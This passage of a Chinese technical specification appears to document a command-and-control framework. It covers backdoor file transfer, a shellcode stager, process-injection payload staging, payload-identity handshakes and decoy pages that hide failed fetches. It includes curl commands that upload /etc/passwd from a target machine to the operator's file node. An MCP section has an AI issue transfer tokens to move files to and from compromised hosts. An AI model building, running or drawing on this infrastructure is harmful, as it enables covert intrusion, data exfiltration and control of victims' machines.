   fileworker 用 crypto/rand 铸 16 位随机密钥 token（内存态、TTL 默认 600s、用后即焚）
   PULL 时 token 绑定「目标分区 + 对象 key」，PUSH 时绑定「目标分区 + 可选的固定对象 key」
   返回 {token, beacon_addr}
③ master 把 beacon_addr + token 写进 0xA5/0xA6 任务内容（token 对被控端不透明）
④ 被控端凭 token 直连 fileworker 数据面（:listen_beacon 的随机路由）收发文件
⑤ 服务端把 token 解析为真实对象（PULL：grant.Bucket + grant.ObjectKey；PUSH：服务端生成 key）
   PULL 完成/握手通过时消费 token；temp 对象取完即删，file 对象取完保留源对象
```

> **落地文件名（0xA5 第 3 段）**：master 在编排时归一为**单段文件名**——按 `/` 与
> `\` 两种分隔符取末段，拒绝空名、`.` 与 `..`。后门侧按「目标目录 + 文件名」字符串
> 拼接落地路径，文件名带分隔符就会落到目标目录之外。master 跑在 Linux，
> `filepath.Base` 不认 `\`（Windows 路径会被原样返回），因此归一口径不走它。

#### 6.1.1 统一帧协议（file-plane v2）

文件面只有**一套帧协议**，HTTP 与 WebSocket 是它的两个传输外壳。帧的定义在
`pkg/beacondp/fsproto.go`（事实来源），四棵后门模板树各存一份逐字节一致的副本
（`tools/fsproto.go`），由 `internal/httpworker/builder` 下的 parity 测试守护。

```
包   = AES-128-GCM(nonce12 ‖ enc(明文) ‖ tag16)      nonce 每包随机
明文 = [4B 大端: 帧头 JSON 长度][帧头 JSON][原始数据]
帧头 = {"t":"<帧类型>","id":"<会话标识>","seq":n,"off":n,"len":n,
        "total":n,"name":"<展示名>","extra":"<附加元数据>","obj":"<对象key>",
        "k":"<会话密钥 hex>","err":"<原因>"}
AAD  = "vb2fs|<方向 req/rsp>|<会话标识>"
```

- **帧头整体被加密**：偏移、长度、文件名不出现在链路上；接收端解密后才拿到它们。
- **AAD 独立命名空间**：`vb2fs|` 与既有数据面帧的 `vb3|` 隔离，两个协议面互不接受
  对方的帧；方向与会话标识进入认证范围，被篡改的帧无法跨方向、跨会话重放。
- **包大小上限**：HTTP 每个包 ≤ 512 KiB、WebSocket 每条消息 ≤ 1 MiB；超限服务端直接
  拒绝（HTTP 回 413，WebSocket 断连）。原始数据按「上限减去协议开销与帧头预算」
  切分（HTTP ≤ 512 KiB−1 KiB，WebSocket ≤ 1 MiB−1 KiB）。
- **写入按帧内偏移定位**：服务端 `WriteAt(data, offset)`，不依赖「发送方分片长度
  等于某个常量」的隐含约定；同一偏移重传覆盖同一段字节，已收字节数不重复累加。

**帧类型**：`hello` / `helloack` / `open` / `openok` / `get` / `chunk` / `chunkok` /
`end` / `endok` / `err`。两种传输的帧词汇完全一致。

#### 6.1.2 传输与流程

| | HTTP | WebSocket |
|---|---|---|
| 端点 | `POST /api/v1<RAPI[3]>` 拉 / `<RAPI[4]>` 推 | `ws://…/api/v1<RAPI[0]>` 拉 / `<RAPI[2]>` 推 |
| 会话串接 | `X-VB-Session` 请求头 | 连接即会话 |
| 包上限 | 512 KiB | 1 MiB |

**拉取（文件节点 → 被控端）**

```
hello(pull) → helloack（回带会话标识、会话密钥、对象 key、总长度）
get{off}    → chunk{off,len,data}    取数：被控端声明已收到的偏移
get{off≥total} → end{total}          取完
```

**推送（被控端 / 监听器 → 文件节点）**

```
hello(push) → helloack（回带落盘对象 key）
open{name,total} → openok{obj,total}
chunk{seq,off,data} → chunkok{off,received}
end → endok{obj,size}                落盘并按凭据绑定的类别登记元数据
```

**传输方式在编译期确定**：后门生成菜单的编译选项里有「文件传输」互斥单选组
（HTTP / WebSocket），选中的那一个写进后门配置的 `FILE_TRANSPORT`（编译期常量）。
后门产物里**只有所选传输的那一条收发路径**，另一套被编译器裁掉；传输方式不进
任务内容（0xA5 / 0xA6 的内容格式不变）。

| 传输 | 拉取路由 | 推送路由 |
|---|---|---|
| WebSocket（缺省） | `RAPI[0]` | `RAPI[2]` |
| HTTP | `RAPI[3]` | `RAPI[4]` |

**其它通道不随该选项改变**：插件加载（0xA8）固定走 WebSocket `RAPI[1]`；进程注入与
克隆（0xA3 / 0xB4）的载荷拉取固定走任务指定的 HTTP 路由；stage 分段拉取
（`RAPI[5`）是纯二进制 + CRC32 校验和链，不属于帧协议范畴。

#### 6.1.3 破坏性切换

文件面协议 v2 是**破坏性切换**：旧后门与新文件节点、新后门与旧文件节点都不再互通
（旧后门连新节点时握手必然失败，文件节点回「凭据无效或已使用」）。master 在编排
文件类任务（0xA5 / 0xA6 / 0xA8 / 0xA3 / 0xB4）前校验「主机 `caps` 含
`file_proto_v2`」且「目标文件节点 `features` 含 `fs_proto_v2`」，任一不满足即返回
可读错误，**不做降级回落**。升级顺序：**先升文件节点，再重新编译并部署全部后门**。

文件节点的 RPC 契约未变，规范标识恒为 `file/v1`——数据面协议版本由
`features` / `caps` 承载，不占用规范标识的版本位。

### 6.2 stage 分段拉取（RAPI[5]，C stager）

C stager 运行期从文件节点的 RAPI[5] 随机路由分段拉取 `shellcode/windows`：

```
GET /api/v1<RAPI[5]>?offset=<n>&checksum=<8位hex CRC32>
```

- 512 KiB 二进制分片；`offset` MUST 对齐；首请求 `offset=0&checksum=00000000`。
- CRC32 MUST 使用 IEEE 多项式 `0xEDB88320`（Go `hash/crc32.ChecksumIEEE`），覆盖已收到的
  二进制前缀；服务端按该偏移的前缀 CRC 校验后才返回真实分片。
- 响应 MUST 显式设置 `Content-Length` 并 MUST NOT 使用 `Transfer-Encoding: chunked`；
  同时带 `X-Stage-Total`（二进制总长）、`X-Stage-Offset`、`X-Stage-CRC32`（全量 CRC32）。
- 校验失败、缺载荷、非法 hex、非对齐/越界 `offset` 一律返回 HTTP 200 + 同形诱饵
  （稳定伪随机 body），不返回可区分状态码；stager 以最终 CRC 校验兜底，不一致绝不执行。
- 文件节点 MUST NOT 提供任何固定路径的免凭据载荷端点：曾经的 `/api/v1/getcode` 已删除，
  未匹配路径一律落到伪装页。stager 只走 RAPI[5] 分段拉取；拉不到合法分片即失败退出，
  MUST NOT 回退到任何固定路径，也 MUST NOT 执行未通过最终 CRC 校验的字节。
- WS 拉取（RAPI[0]）在对象投递完成后由服务端关闭连接，新客户端按 `Totalsize` 主动停止。
  0xA3 已不再走 WS 常驻 key 拉取（现语义为进程克隆，走 RAPI[3] 的一次性 token 拉取）。

### 6.3 数据面密文格式（认证加密迁移）

数据面载荷（WS 帧、HTTP 信封、终端通道的后门侧帧）统一用对称加密。
密文有三种格式，**服务端与后端侧都能自动判别**，因此可以逐端灰度升级：

| 格式 | 线上形态 | 加密 | 完整性 |
|---|---|---|---|
| 旧格式（v1） | `hex(CBC(CT))` | AES-128-CBC | 无 |
| 随机 IV（v2） | `"v2:" + hex(IV ‖ CBC(CT))` | AES-128-CBC | 无 |
| 认证加密（v3） | `"v3:" + hex(nonce12 ‖ CT ‖ tag16)` | AES-128-GCM | 有 |

- **判别只看 ASCII 前缀**（`v2:` / `v3:`），不能靠密文长度：CBC 没有认证，
  把旧密文按新格式解会得到「长度合法但明文错误」的明文，静默更难发现。
- **v3 带 AAD**：除密文外还认证一段附加数据（方向 + 内容标识）。AAD 让被篡改的
  帧无法**跨方向、跨内容**重放——同一把密钥下的不同方向/对象因此互不接受
  对方的帧。内容标识按数据面取双方都知的值：文件面用会话标识、终端面用会话
  密钥指纹、代理面用 stream token。
- **能力声明走受保护的通道**，不再依赖明文请求头：
  - 终端面：连上后先发一条加密的能力声明帧（`XVB3CAP|<版本>`，用会话密钥加密）；
  - 代理面：控制隧道的 `hello|proxyv1|<版本>` 帧（控制隧道由 access_key 鉴权）。
  明文请求头 `X-VB-Cipher` 降级为**提示**：`X-VB-Cipher` 可以被链路上的攻击者
  剥掉，能力声明放在那里就等于没有声明。
- **声明即承诺（fail-closed）**：本端声明了 v3 就只接受 v3 密文，收到更弱的
  格式一律拒收。否则中间人只要让对端降级，整条会话就退回无认证的 CBC，
  而双方都以为还在用新格式。
- **双向兼容**：未声明能力的对端（存量后端）继续走旧格式，四种组合都能正常
  收发，不丢帧。存量后端**无需重新编译**即可与新节点互通。
- **实现单一来源**：服务端 `pkg/crypto` 与四棵后门模板树的 `tools/aestools.go`
  除包名外逐字节一致，由 `internal/httpworker/builder/cipher_parity_test.go` 守护；
  密文行为用例也逐字节一致（`pkg/crypto/crypto_test.go` ≡ 各树
  `tools/aestools_test.go`）。
- **文件面只用认证加密格式**：文件面协议 v2（§6.1）不再提供格式协商，也不再有
  `cv` 能力声明字段——密文一律是
  AES-128-GCM，AAD 绑方向与会话标识。握手帧同样用认证加密密封（应答的加密密钥是
  **凭据**，此刻会话密钥还没确立，故应答的 AAD 里不含会话标识）。文件面因此不受
  本节「旧格式仍可解密」与「按观测结果渐进切换」两条约束——该两条只适用于终端面
  与代理面。
- **不在迁移范围**：master 存储侧（接入密钥、会话令牌）继续用旧格式的确定性
  加密（存量密文要解得开）。

> **密钥来源与密文格式正交**：本节的版本标记/随机 IV 规则与「用哪把钥匙」互不影响。
> 三条数据面的密钥来源都是**目标节点铸发**：文件面是凭据握手签发的一次性会话密钥
> （§6.4），终端面是 pty_worker 按会话铸发的会话密钥，代理面是 proxy_worker 按 stream
> 铸发的帧密钥；换来源不改变任何格式规则。

### 6.4 文件数据面：凭据握手与一次性会话密钥

**动机**：master 只做资源协调，不持有数据面密钥材料。文件面的会话密钥由文件节点
在握手时现场签发，不需要任何跨进程共享秘密。

**凭据**：由**文件节点**铸发，只存在文件节点进程内存，形态是 32 位十六进制
（解码后 16 字节，正好是 AES-128 的密钥长度）。master 向**用户选定的文件节点**
申请（`GrantTransfer` / `GrantOperatorAccess` / `GrantCurlUpload`），拿到的凭据
原样写进任务内容或返回给浏览器；master 不解释、不派生、不落库、不参与加解密。

**握手（WebSocket 与 HTTP 通用，帧格式见 §6.1.1）**：

```
后门                                      文件节点
 │ 首帧 hello：凭据做 AES-128-GCM 密钥       │
 │ {m:"XTDPC2", f:<凭据指纹>, n:<nonce>, o:<pull|push>} │
 ├────────────────────────────────────────►│ 遍历内存凭据表逐把试解
 │                                          │ magic 与指纹同时命中者胜出
 │                                          │ 消费该凭据（单次使用）
 │◄────────────────────────────────────────┤ 签发一次性会话密钥 + 会话标识
 │ 应答 helloack：凭据加密（GCM）             │ {t:"helloack", id:<会话标识>, k:<会话密钥 hex>, ok:<对象 key>, sz:<总大小>}
 │                                          │
 │ 后续数据帧：会话密钥加密，AAD 绑方向与会话标识 │
```

- **凭据指纹** = `hex(sha256(凭据原始字节)[:8])`，在密文内传递，不构成凭据泄露；
  它把「试解命中」收紧为确定性判定。
- **会话密钥**由文件节点独立随机生成（16 字节），与凭据不同、不可由凭据推导，
  只对本次传输有效；传输完成后双方各自销毁。HTTP 通道的会话标识放在
  `X-VB-Session` 请求头（公开标识，非秘密）。
- 凭据失败（无效 / 已过期 / 已消费）一律回「凭据无效或已使用」，不区分是哪一把；
  服务端无法确定凭据时没有可用的加密密钥，只能**明文**回错误。
- **握手帧也是认证加密格式**：应答的加密密钥是**凭据**（会话密钥此刻还没确立），
  故应答的 AAD 里不含会话标识；这不再需要退回旧格式。

**能力协商与切换**：文件面是**破坏性切换**——见 §6.1.3（协议版本由
`file_proto_v2` / `fs_proto_v2` 能力位承载）。

**凭据表**：三类凭据共用文件节点的同一张内存授权表，统一上限 100（缺省，可配）；
超限时淘汰最早创建且未被数据面会话占用的一把。

**终端链路（例外）**：0xB3 第 2 段会话密钥本身是每会话一次性秘密，直接用作终端帧密钥，
**不改 0xB3 内容格式**——该段恒为 32 个十六进制字符（解码后 16 字节），由 pty_worker
按会话铸发。

**不在本能力范围**：master 存储侧密钥、stage 分段拉取（C stager 链路无 AES，CRC32
校验和链）。0xB5 代理隧道与 0xB3 终端链路各自用节点铸发的独立密钥（见 §5.5 与 §5.3）。

### 6.5 产物推送的一次性凭据（监听器节点 → 文件节点）

编译产物从监听器节点推到文件节点，走**与被控端回传文件同构**的一次性凭据链路。

- **签发**：master 调文件节点的 `GrantTransfer(direction=PUSH, bucket=...)` 申请；
  凭据由**文件节点**铸造、只存节点内存，形态 32 位十六进制（解码后 16 字节）。
  master 只做转发，不落盘、不进日志、不进审计。
- **绑定**：凭据绑定目标分区与要登记的元数据类别：
  - `trojan` 分区（通用产物）→ 登记 `FILE_META_TROJAN`；
  - `shellcode` 分区（常驻载荷）→ 绑死常驻对象 key `windows` / `stager`，不登记元数据；
  - `temp` 分区（注入/克隆载荷）→ 绑死**本次请求独立**的对象 key（`vb-inject-` 前缀），
    不登记元数据，被控端取走后该对象即删；该对象另有 30 分钟自动失效与 100 MiB 容量
    封顶（见 §5.2 的中转分区分发物生命周期），见 §7.5 的 0xB4 / 0xA3 编排；
  - `sync` 分区 → 被控端回传（既有语义）。
  绑定固定对象 key 时对象 key 即该 key；未绑定时由文件节点生成并在握手应答里回带。
- **传输**：与被控端回传文件**完全同构**（同一套帧协议，见 §6.1.1）：监听器节点以
  凭据加密握手首帧（凭据即首帧密钥），文件节点试解命中即**消费该凭据**并签发
  一次性会话密钥，后续分片一律用会话密钥加密。走 HTTP 数据面推送路由
  （`RAPI[4]`）。字节流直连文件节点，不经 master。
- **失效**：握手即消费，同一把凭据不可重放；凭据本体不出现在任何明文通道。
- **权限面**：监听器节点**不持有**文件节点的接入密钥，它能做的只有「把这一个产物
  推进指定分区」这一件事——不能读对象、不能删元数据、不能铸发其它直传凭据。
- **元数据自动登记**：产物走数据面推送后，元数据由数据面按凭据绑定的类别自动登记，
  监听器节点**不再**调用 `RegisterFileMeta`。

### 6.6 操作员直传协议（临时访问凭证）

目标：操作员（浏览器）收发文件的字节流**不经 master 中转**，交互对齐 OSS 的
控制面/数据面分离：元数据浏览走 RPC（控制面），字节流凭临时凭证直连（数据面）。

```
① 浏览器 → master：POST /api/v1/c2/filegrant {kind, direction, id?, filename?}
   （master 校验操作员会话与权限天花板）
② master → fileworker：GrantOperatorAccess（username/role/bucket/direction/object_key/
   capabilities/use_capabilities/ttl_seconds）
   fileworker 用 crypto/rand 铸 32 位随机凭据（内存态、绑定 桶+对象+方向+操作员；
   有效期按请求里的 ttl_seconds，master 为操作员直传显式约定 30 分钟——
   慢链路上一次完整的大文件收发未必跑完，断点续传的凭证窗口必须覆盖它；
   请求不给 ttl_seconds 时取节点缺省 5 分钟），PUSH 时服务端生成对象 key 回带
③ master → 浏览器：{credential, api_addr, object_key, expires}
   api_addr 是**带 scheme 的绝对 URL**（如 http://1.2.3.4:27002）：浏览器拿到
   host:port 会当相对路径解析，请求会打到页面自己的 origin 上而到不了文件节点
④ 浏览器直连 fileworker 操作员面（:listen_api）收发：
   GET  /api/v1/object            下载（凭据走 X-VB-Cred 请求头，不进 URL 查询串；
                                   带 Range 时回 206 支持断点续传，见 §6.9）
   HEAD /api/v1/object            只读查询（下载方向回 Content-Length/ETag/
                                   Accept-Ranges，上传方向回 X-VB-Received）
   POST /api/v1/object            分片上传（凭据走 X-VB-Cred 请求头；
                                   multipart 字段 file + index（分片序号，1MB 步长）
                                   或 offset（字节偏移）；桶与 key 由凭据绑定，
                                   客户端不可指定；响应回带 received=已收字节数）
   （浏览器 → 文件节点是跨源请求，文件节点的操作员面统一回
    Access-Control-Allow-Origin: * 并应答 OPTIONS 预检；
    预检的 Access-Control-Allow-Headers 必须含 X-VB-Cred —— 浏览器直连本节点时
    带的是自定义头，缺了它预检就会失败，控制台的文件上传/下载根本发不出去；
    断点续传还需要 Allow-Methods 含 HEAD、Allow-Headers 含 Range/If-Range，
    以及 Expose-Headers 暴露 Content-Range/ETag/X-VB-Received——跨源响应默认
    只暴露简单响应头，读不到 Content-Range 就不知道该从哪个字节继续）
   上传方向的对象 key **一律由文件节点生成**：请求里带的 object_key 被忽略，
   否则调用方能把上传凭据绑到他人文件的 key 上并就地覆盖它。
   上传有上限：单次请求体 64 MiB、分片序号上限 1024（否则 index=1e9 会在 1 TiB
   处写出表观 1 TB 的稀疏对象）、单对象总长上限 1 GiB（字节偏移不受分片数约束，
   没有这道闸时一把上传凭据能把节点磁盘写满）；分片上传收尾按实际写入长度
   截断目标对象，短内容覆盖长内容不留旧尾巴。
⑤ 上传完成后浏览器 → master 登记/加工（RegisterFileMeta / ProcessPlugin，走 RPC）
```

与 `GrantTransfer` 的分工：**`GrantTransfer` 面向被控端数据面**（一次性、temp/file/plugin/shellcode
拉取白名单，sync/trojan/shellcode/temp 推送白名单；temp 取完即删，temp 供 0xA3 进程克隆与
0xB4 进程注入中转本次载荷，plugin 供 0xA8 插件加载），
**`GrantOperatorAccess` 面向操作员直连面**
（短 TTL、PULL 可续传、PUSH 供分片复用、全桶分区按矩阵开放）。两者共用同一个内存授权表与 janitor。

权限天花板（master 申请时预过滤，worker 在 `operatorPolicy` 里独立复核——
即使 master 被攻破，越权申请仍在 worker 侧被拒）：

判定依据是**权限点**（见 `pkg/perm` 的权限点目录），不是角色名：

| 桶 | PULL 下载 | PUSH 上传 |
|---|---|---|
| `sync` | `file:op` | 不开放（被控端回传专用） |
| `temp` | `file:op` | `file:op` |
| `file` | `file:op` | `file:op` |
| `plugin` | `file:op` | `file:danger` |
| `trojan` | `implant:danger` | 不开放（http_bind_worker 产物专用） |
| `shellcode` | `implant:danger` | 不开放（http_bind_worker 产物专用） |
| `cred` | 不开放（凭据本只走控制面） | 不开放（凭据本只走控制面） |

`cred` 分区对一切数据面凭证关闭：任何角色（含 admin）、任何方向都拒绝签发；
被控端数据面也不存在能命中 `cred` 桶对象的路径。凭据的唯一读写路径是
`FileWorkerService` 的四个凭据本方法（见 §10.2）。

`GrantOperatorAccessReq` 的两个 additive 字段承载这层判定：

- `repeated string capabilities = 8`：master 解析出的当前操作员权限点清单
  （master 背书），fileworker 侧按清单复核。
- `bool use_capabilities = 9`：true = 按 `capabilities` 判定；false = 回落到旧版
  master 的角色名判定（`role == "admin"`）。

回落规则：新版 master 恒置 `use_capabilities=true`，因此「权限点为空」表示
「该操作员没有任何权限点」，不会被误当成「未启用能力判定」而放行；旧版 master
不下发清单（`use_capabilities=false`）时按角色名判定，保证新旧组合都能工作。

元数据操作的权限约定：列表对持有相应 `view` 权限点的账号开放；删除统一要
`file:danger`（sync/file/plugin/trojan 同规则）。

### 6.7 MCP 接入面申请直传凭证（同一链路）

MCP 工具 `file.object.grant` 与控制台 `POST /api/v1/c2/filegrant` 走**完全同一条**
授权链路，只是入口不同：

```
① AI → master：POST /mcp  tools/call {name:"file.object.grant",
   arguments:{bucket, direction, object_key?|filename?}}
   （master 按 MCP key 绑定账号的**当前**权限点做预过滤）
② master → fileworker：GrantOperatorAccess（username=key 绑定账号/bucket/direction/
   object_key/capabilities/use_capabilities=true）
   fileworker 用同一份 operatorPolicy 独立复核
③ master → AI：{token, api_addr, object_key, expires}
```

要点：

- **不新增协议**：MCP 路径不引入第二套授权机制，也不放宽桶/方向矩阵。
  master 预过滤用的判定依据与上表完全一致（`operatorGrantAllowed`），
  fileworker 侧仍是 `operatorPolicy` 独立复核，MCP 与控制台两侧规则一致。
- **身份口径**：MCP 路径的「操作员」是 MCP key **绑定账号**，不是发起请求的
  客户端；`username` 字段回填该账号，`capabilities` 携带该账号当前解析出的
  权限点清单。绑定账号权限被收紧后，后续申请立即按新权限判定。
- **凭证只出现在本次响应里**：token 不写执行日志、不进审批参数摘要、
  不进 `mcp_call_stat`，也不回显在控制台列表。AI 侧应把 token 当作短时材料，
  用完即弃，不要回显到会话文本或持久化记录里。
- **对象 key 与记录 id 不可混用**：下载凭证按**对象 key** 寻址，
  删除类工具按**元数据记录 id** 寻址；两者由 `file.store.list` /
  `file.sync.list` 的 `path`/`id` 字段分别给出。

shellcode 类「生成即下载」的产物同样走本协议：master 编排 http_bind_worker 生成后，
直接向文件 worker 签发 shellcode 分区的 PULL 凭证随响应返回，浏览器直连取回。

新 stager 的运行时拉取走文件节点数据面的 RAPI[5] 随机路由（见 §6.2）：读取
`shellcode/windows` 常驻载荷（**不是** `stager` 自身），按 CRC32 校验和链分段拉取。
文件节点不提供固定路径的免凭据下载入口（原 `/api/v1/getcode` 已删除）：拉取失败
即退出，不存在回退通道。操作员应先生成 Windows Shellcode，再生成 stager；stager
编译期写入目标文件节点的 RAPI[5] 路由，重生成该节点路由会使存量 stager 失联
（与后门写死 API/RAPI 的既有约束一致）。

### 6.8 临时上传凭证协议（面向只有 curl 的目标机）

目标：补上「目标机上只有 `curl`、没有后门也没有文件通道」的场景——操作员（或 AI）
给某个文件节点铸发一把 **32 位十六进制一次性凭证**（16 字节），交给目标机执行一条 `curl` 命令，文件直接
落到该节点的**回传文件（sync）桶**，随后在控制台的「回传文件」列表里与被控端回传的
文件完全同构。

```
① 操作员/AI → master：POST /api/v1/c2/curlkey/create {fileworker?, ttl_seconds?}
   （master 校验会话与 file:op 权限点，并按节点的**有效能力清单**确认它支持本能力）
② master → fileworker：GrantCurlUpload(username/role/ttl_seconds/capabilities/
   use_capabilities=true)
   fileworker 用 curlUploadPolicy 独立复核（须持 file:op），用 crypto/rand 铸
   16 位凭证并登记进内存授权表（curl 类：存活上限 50 把，超出按签发顺序淘汰最早的一把）
③ master → 操作员/AI：{key, key_id, upload_url, expires}
   key **只在这一条响应里出现**：不回显、不落日志、不进审批记录与调用统计；
   upload_url 是带 scheme 的绝对地址（数据面 :27003 + 独立路径段 + ?key=）
④ 目标机（只有 curl）→ 文件节点数据面：
   POST /api/v1/curl/<curl_route>?key=<32位十六进制凭证>&name=<展示文件名>
   PUT  /api/v1/curl/<curl_route>            （同上）
     - 裸请求体：curl --data-binary @/etc/passwd
     - multipart：curl -F file=@/etc/passwd
     - 凭证也可放在请求头 X-VB-Curl-Key（给不便在 URL 里放凭证的调用方留的备选）
⑤ 文件节点：先做**不消耗凭证**的廉价校验（方法、体积上限、展示文件名），通过后以
   单次原子操作完成「校验凭证 + 消费凭证」→ 落 sync 桶（对象 key 由服务端生成）
   → 登记 file_sync 元数据 → 回包 {key, filename, size, size_text}
⑥ 操作员/AI：控制台「回传文件」Tab 或 MCP file.sync.list 看到该文件，照常下载 / 投递
```

要点：

- **字节流不经 master**：目标机直连文件节点数据面，master 只做铸发与编排。
- **一次性**：凭证受理一次即失效（用掉即焚）。消费**之后**的失败（落盘失败、连接中断）
  不恢复凭证——恢复会让一把泄露的 key 可以被无限重试。
- **先校验后消费**：方法错误、体积超限、文件名非法都**不消耗**凭证，操作员可以
  换一把新的一次次试；只有真正受理时才消费。
- **固定落 sync 桶**：签发方不可指定分区（请求消息里刻意没有 bucket / direction /
  object_key 字段），与被控端回传的文件同分区、同元数据结构。
- **对象 key 由服务端生成**：客户端只提供展示名（`?name=` > multipart 文件名 >
  对象 key），展示名不含路径分隔符与控制字符。
- **不泄露后门命名空间**：端点路径段是独立配置项 `curl_route`（随机），
  **不占用 `routes[]` 的任何一个下标**，也不出现在任何后门二进制里。
- **TTL 钳制**：master 与 worker 两侧都把有效期钳制在 60–3600 秒。
- **凭证只在内存**：文件节点重启后存活的凭证全部作废（那些 key 真的死了），
  master 不落影子表，列举实时向节点问。
- **未实现即优雅降级**：不实现这三个方法的节点返回 UNIMPLEMENTED，master 翻译成
  「文件节点版本过低」提示；按能力清单判定时相关工具对未声明的节点**不出现**（fail-closed）。

curl 上传端点的错误一律回**结构化 JSON**（HTTP 状态码 400/401/405/413 + 同名业务码），
不落到安全狗伪装页——目标机上需要能分辨「地址错了」「方法错了」与「凭证错了」。
路径本身写错时返回伪装页是正确行为。

### 6.9 操作员面断点续传

操作员直传面支持 HTTP 原生 Range 续传（下载）与按偏移续传（上传）。续传的凭据
语义不变：**同一把凭据在有效期内可多次使用**——此前这句话只兑现了「重下」，
没有兑现「续传」。

**下载（GET）**

| 请求 | 响应 |
|---|---|
| 无 `Range` | 200 + 全量 body，带 `Accept-Ranges: bytes` 与 `ETag` |
| `Range: bytes=<起>-<止>` / `bytes=<起>-` / `bytes=-<尾N>` 命中 | 206 + `Content-Range: bytes <起>-<止>/<总长>`，body 是对象的那一段 |
| `Range` 语法非法或范围单位不认识 | 忽略该头，200 + 全量（RFC 允许服务端忽略） |
| 起点 ≥ 对象长度 | 416 + `Content-Range: bytes */<总长>`，不带对象内容 |
| 带 `If-Range` 且与当前 `ETag` 不一致 | 200 + 全量（对象已被覆盖写，不得按旧偏移续） |

`ETag` 由「分区 + 对象 key + 对象长度 + 修改时间」派生，覆盖写后指纹必变。

**上传（POST）**

- 写入位置取自 `offset`（字节偏移）或 `index`（分片序号，1MB 步长）；后者是前者的特例。
- 服务端以**对象在存储中的实际长度**为「已收字节数」真值，每次成功写入后在响应里
  回带 `received`。取盘上长度而不是内存计数：节点重启后内存计数清零，盘上对象
  仍在，以盘上长度为准续传口径才不漂移。
- 写入位置**越过已收字节数**（空洞）一律拒绝：409 + `expected_offset`。允许空洞的话，
  对象长度就不再等价于「已收到的连续字节数」，客户端无法从服务端状态推断该从哪儿继续，
  续传就会拼出带零字节的坏对象。
- `HEAD /api/v1/object` 是只读查询：上传方向回 `X-VB-Received`，下载方向回
  `Content-Length`/`ETag`/`Accept-Ranges`。客户端断线后据此与服务端对齐真值再续。

**边界**

- 续传在**同一把凭据的有效期**内成立（master 为操作员直传约定 30 分钟）。
  凭证只绑定一个对象（下载）或一个上传槽位（上传），爆炸半径不随时间增长。
- 跨页面刷新续传**不做**：凭据只在申请响应里出现一次，不落浏览器存储。
- 被控端数据面（后门拉取/回传）的续传不在本节范围——那要改后门模板与一次性凭据语义，
  另行变更。
- 老节点不解析 `Range`（回 200 全量）：客户端据此自动回落为整份下载，**无需后端配合**。

## 7. 监听器与后门之间的协议（不属于本 RPC 契约）

> 本章描述**内置 HTTP 实现**（`http_bind_worker`，规范标识 `http/v1`）与后门之间的
> 线上形态。**它不在 master ↔ worker 的 RPC 契约内**：协议身份由节点自述，master 不感知、
> 不代管、不透出塑形摘要。第三方监听器实现者自定传输、加密与上线握手——本章不构成约束。
> 行为基线见 `openspec/specs/beacon-protocol/` 与 `http-beacon-profile/`；
> **beacon 侧（植入体作者）的收敛规范见 `spec/beacon-development.md`**
> （任务目录、caps 注册表、文件/终端/代理/横向面对接与护栏，配套 `beaconsdk`
> 契约层与 `examples/beacon-tcp` 示例）。

### 7.1 控制面 v2 与载荷身份校验

控制面 v2（破坏性）：Beacon 用 RSA-OAEP 把自生成的 32-byte 会话密钥交给监听器，
后续请求以 beacon id 头标识会话、以 AES-256-GCM 密封载荷并带时间戳/nonce 防重放。
主机 ID 是稳定的 `beacon_id`（`beacon_salt + 主机指纹` 派生），`c2_hostinfo.session_key`
仅在 `profile.crypto.persist_session=true` 时保存会话密钥；worker 重启后按 beacon_id
惰性恢复，无法恢复时返回会话失效，Beacon 自动重新握手。旧 `PHPSESSION`/`getlive`/
共享密钥 AES-CBC 控制面已删除，升级后必须重新生成并部署全部载荷。

三条数据面的加密材料都由目标节点按会话 / 按 stream 铸发（§6.4），后门配置里不再有部署级通讯密钥。

**载荷身份校验（payload proof）**（控制面握手的一部分，破坏性）：

- 每次编译生成一份载荷时，监听器生成一个**载荷标识** `payload_salt`（16 字节随机，hex 32 字符）
  与一份**载荷密钥** `payload_key = HMAC-SHA256(payload_secret, payload_salt)`（32 字节）。
  `payload_secret`（32 字节随机）只保存在监听器本地：它不进载荷、不进 `meta_json`、
  不进日志，也 MUST NOT 被轮换（轮换会让全部存量载荷的证明校验失败）。
  载荷里只有 `payload_salt` 与派生出的 `payload_key`。
- 握手材料因此有两种长度布局，**只按长度判别**（73 / 121 字节），不需要额外版本位：
  - 老格式：`[0x02][ts(8)][nonce(16)][key(32)][beacon_id(16)]`（73 字节）
  - 新格式：老格式 + `[payload_salt(16)][proof(32)]`（121 字节）

  其它长度一律拒绝。
- `proof = HMAC-SHA256(payload_key, "vb2-payload" ‖ ts(8) ‖ nonce(16) ‖ beacon_id(16) ‖ session_key(32))`。
  证明覆盖本次握手的时间戳、nonce、主机标识与会话密钥：抓包重放无效，一份证明不能拿去
  声明另一个主机身份。监听器用收到的 `payload_salt` **重新派生** `payload_key` 并以
  **常量时间比较**校验；不匹配即拒绝握手。域分隔前缀 `vb2-payload` 与控制面握手证明
  （`vb2-getlive`）分开，两个证明不能互相套用。
- 校验发生在建立任何会话**之前**：证明不通过时 MUST NOT 写待确认会话、不建主机条目、
  不落任何状态。监听器秘密缺失时任何新格式握手都被拒绝（拿不到判据就不放行）。
- 校验模式 `crypto.payload_proof`：`required`（缺省）/ `optional`。
  - `required`：握手 MUST 带有效证明，无证明的老格式握手一律拒绝；
  - `optional`（过渡期）：接受无证明的老格式握手并写 worker 系统日志告警；
    该主机 MUST NOT 被记为「已通过载荷证明」。
- 绑定策略 `crypto.payload_bind`：`loose`（缺省）/ `strict`。监听器持久化
  `payload_salt → beacon_id` 绑定（`payload_binding` 表，**只存公开值**，不存载荷密钥、
  监听器秘密或会话密钥）：
  - `loose`：同一载荷可对应多个主机标识（一份载荷投放多台），冲突只记录不拒绝；
  - `strict`：同一载荷同时只允许一个主机标识，换标识的握手被拒绝并留痕。

  既有绑定在任何策略下都 MUST NOT 被改写——只刷新最近握手时间，后来者抢不走先来者的绑定。
  绑定存储不可用时：`strict` 不放行，`loose` 记录后放行。
- **破坏性**：监听器默认 `required`，存量载荷（老格式握手）上线会失败，MUST 重新编译并
  重新部署全部载荷。过渡做法：先把 `crypto.payload_proof` 置 `optional`，待存量载荷替换完毕后
  改回 `required`。
- 载荷标识随产物元数据登记（trojan 桶 `extra` 第三段 `operator|arch|payload_salt`），
  操作员据此回答「这台主机跑的是哪份产物」。该字段走元数据的自由格式位，不进 gRPC
  消息体，故本规范**不涉及 `proto/*.proto` 变更**。

**shellcode 产物的独立 BeaconSalt**：`windows` shellcode 载荷编译时 MUST 使用**本次构建专属**的
16 字节随机 BeaconSalt，而不是监听器配置里的 worker 级 salt。这样每份 `windows` 产物
